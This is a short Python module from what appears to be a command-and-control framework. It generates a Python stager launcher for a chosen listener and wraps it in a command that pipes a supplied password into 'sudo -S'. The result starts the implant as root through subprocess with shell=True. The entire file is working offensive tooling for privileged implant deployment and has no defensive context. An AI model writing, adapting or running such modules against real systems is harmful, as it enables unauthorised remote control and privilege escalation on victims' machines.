from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        # extract all of our options
        listener_name = context.params["Listener"]
        user_agent = context.params["UserAgent"]

        # generate the launcher code
        launcher = context.main_menu.stagergenv2.generate_launcher(
            listener_name,
            language="python",
            user_agent=user_agent,
        )

        if launcher == "":
            raise ModuleValidationException("Error in launcher command generation.")

        password = context.params["Password"]

        launcher = launcher.replace('"', '\\"')
        launcher = launcher.replace("echo", "")
        parts = launcher.split("|")
        launcher = f"python3 -c {parts[0]}"
        return ModuleResult(
            data=f'import subprocess; subprocess.Popen("echo \\"{password}\\" | sudo -S {launcher}", shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)'
        )
